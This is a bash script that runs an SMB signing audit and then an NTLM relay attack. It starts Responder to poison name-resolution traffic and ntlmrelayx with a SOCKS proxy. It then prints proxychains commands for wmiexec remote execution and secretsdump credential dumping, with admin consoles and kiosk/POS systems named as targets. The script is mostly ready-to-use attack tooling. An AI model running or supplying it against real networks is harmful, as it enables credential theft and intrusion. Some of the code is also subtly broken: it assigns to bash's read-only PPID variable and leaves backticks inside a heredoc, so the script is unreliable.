#!/usr/bin/env bash
# 07_smb_relay.sh — Phase 5 SMB signing audit + NTLM relay orchestration (lab-first).
# Usage: sudo ./07_smb_relay.sh <iface> <targets.txt>
# targets.txt: one IP/host per line, lab-audited first (the audit below is read-only).
#
# Preconditions:
#   - ntlmrelayx needs TCP 445 and optionally 80 on the attacker host: set
#     SMB = Off and HTTP = Off in /etc/responder/Responder.conf, otherwise Responder
#     swallows the relayed sessions. The script only warns.
#   - At least one target must report signing "enabled but not required" or be a
#     relay-to-LDAP/HTTP candidate. Requiring SMB signing makes 445 relay fail.
# Artifacts: out/07_smb_signing.txt, out/relay/{ntlmrelayx,responder}.log
set -euo pipefail

IFACE=${1:?usage: $0 <iface> <targets.txt>}
TARGETS=${2:?targets file required}
OUT=out/relay
mkdir -p "$OUT"

for t in nmap responder python3; do
  command -v "$t" >/dev/null || { echo "[!] missing $t (apt install nmap responder)"; exit 1; }
done
ip link show "$IFACE" >/dev/null 2>&1 || { echo "[!] no such iface: $IFACE"; exit 1; }
[[ -s "$TARGETS" ]] || { echo "[!] $TARGETS missing/empty"; exit 1; }

RELAY=""
for c in ntlmrelayx.py /opt/impacket/examples/ntlmrelayx.py "$HOME/impacket/examples/ntlmrelayx.py"; do
  if command -v "$c" >/dev/null 2>&1 || [[ -x "$c" ]]; then RELAY=$c; break; fi
done
[[ -n "$RELAY" ]] || { echo "[!] ntlmrelayx.py not found (apt install python3-impacket)"; exit 1; }
command -v proxychains4 >/dev/null 2>&1 || command -v proxychains >/dev/null 2>&1 || \
  echo "[!] proxychains not installed; SOCKS follow-up commands below will need it"

CONF=/etc/responder/Responder.conf
if [[ -r "$CONF" ]] && grep -qiE '^[[:space:]]*SMB[[:space:]]*=[[:space:]]*On' "$CONF"; then
  echo "[!] Responder SMB=On in $CONF — set 'SMB = Off' or relays to 445 are swallowed"
fi
if [[ -r "$CONF" ]] && grep -qiE '^[[:space:]]*HTTP[[:space:]]*=[[:space:]]*On' "$CONF"; then
  echo "[!] Responder HTTP=On in $CONF — set 'HTTP = Off' or HTTP relays are swallowed"
fi

say() { echo -e "\n[*] $*"; }

say "signing audit — relay candidates must NOT require signing"
nmap -Pn -p445 --script smb2-security-mode -iL "$TARGETS" -oN out/07_smb_signing.txt || true
NOT_REQ=$(grep -c 'Message signing enabled but not required' out/07_smb_signing.txt || true)
REQ=$(grep -c 'Message signing enabled and required' out/07_smb_signing.txt || true)
echo "[*] not required: ${NOT_REQ:-0}; required: ${REQ:-0} — details in out/07_smb_signing.txt"
if [[ "${NOT_REQ:-0}" -eq 0 && "${REQ:-0}" -eq 0 ]]; then
  echo "[!] no SMB2 signing lines parsed; check 445 reachability before relaying"
fi

say "starting ntlmrelayx (SOCKS console on 1080)"
python3 "$RELAY" -tf "$TARGETS" -smb2support -socks > "$OUT/ntlmrelayx.log" 2>&1 & RPID=$!

say "starting Responder on $IFACE (answers LLMNR/NBT-NS/mDNS/WPAD)"
responder -I "$IFACE" -wrv > "$OUT/responder.log" 2>&1 & PPID=$!

cleanup() {
  echo -e "\n[*] stopping relay/responder"
  kill "$RPID" "$PPID" 2>/dev/null || true
  wait "$RPID" "$PPID" 2>/dev/null || true
}
trap cleanup EXIT INT TERM

EXDIR=$(dirname "$RELAY")
cat <<EOF

[+] relay pid=$RPID (log $OUT/ntlmrelayx.log); responder pid=$PPID (log $OUT/responder.log)
[*] Wait for a name lookup or scheduled task to fire; `socks` in the relay console lists sessions.
[*] Pivot through 127.0.0.1:1080 with proxychains (one relay per hash; do not spray while relaying):
      proxychains4 -q python3 $EXDIR/smbclient.py DOMAIN/user@TARGET
      proxychains4 -q python3 $EXDIR/wmiexec.py DOMAIN/user@TARGET
      proxychains4 -q python3 $EXDIR/secretsdump.py DOMAIN/user@TARGET
[*] Target order: DH470/admin console first, then kiosk/POS. Ctrl-C tears both down.

EOF

while :; do
  if ! kill -0 "$RPID" 2>/dev/null; then
    echo "[!] ntlmrelayx exited; see $OUT/ntlmrelayx.log (retry after fixing the cause)"
    sleep 30
  fi
  sleep 3
done
